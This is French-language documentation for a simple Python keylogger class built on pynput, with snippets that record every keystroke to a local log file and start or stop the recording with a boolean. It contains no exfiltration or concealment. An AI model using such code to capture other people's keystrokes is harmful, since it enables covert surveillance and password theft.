## KeyLogger

KeyLogger a été créé dans le but d'implémenter un key logger fonctionnant totalement indépendamment du reste et possédant des méthodes rendant sont utilisation très simple (difficile de faire plus intuitif que '.start()' ou '.stop()')

La documentation utilisée afin de créer ce keylogger a été trouvé [ici](https://nitratine.net/blog/post/python-keylogger/), possédant des informations quant à l'utilisation de [pynput](https://pypi.org/project/pynput/)

***

### Champs

* running, booléen déterminant si oui on non le key logger est en fonction

***

### Initialisation

KeyLogger étant démarré sans aucun paramètre, la seule chose se produisant lors de son initialisation est le démarrage d'un nouveau thread pour la méthode 'start_key_log', vue plus loin

***

### Méthodes

* ### key_log(self, key)

Cette méthode prend en paramètre la touche frappée et récupérée par le Listener pour ensuite l'écrire dans un fichier

```python
logging.basicConfig(filename="logs/key_log.txt", level=logging.DEBUG, format='%(asctime)s: %(message)s')
```

Cette ligne permet de définir dans quel fichier les logs sont écrits ainsi que le formatage de ces logs

```python
def key_log(self, key):
        if self.running:
            logging.info(str(key))
```

Le if-statement vérifie la valeur du champ 'running' avant d'écrire la touche frappée dans le fichier de logs. Si celle-ci devait être fausse, le Listener aurait bien écouté la touche mais rien en aurait été fait (= la touche frappée n'aurait pas été écrite dans le fichier)

Ce choix d'implémentation (celui d'utiliser un booléen) plutôt que d'arrêter/démarrer un listener est beaucoup plus simple. La perte de performance liée à la présence du Listener est négligeable

* ### start_key_log(self)

Cette méthode sert à démarrer le Listener écoutant les frappes de claviers et de le lier au thread du key logger. Elle est immédiatement appelé lors de l'initialisation

```python
def start_key_log(self):
        with Listener(on_press=self.key_log) as key_listener:
            key_listener.join()
```

* ## start(self) / stop(self)

Ces 2 méthodes ne sont là que pour faciliter l'utilisation du key logger étant donné que leur seul rôle est de changer la valeur de 'running'

```python
def start(self):
    self.running = True
```

```python
def stop(self):
    self.running = False
```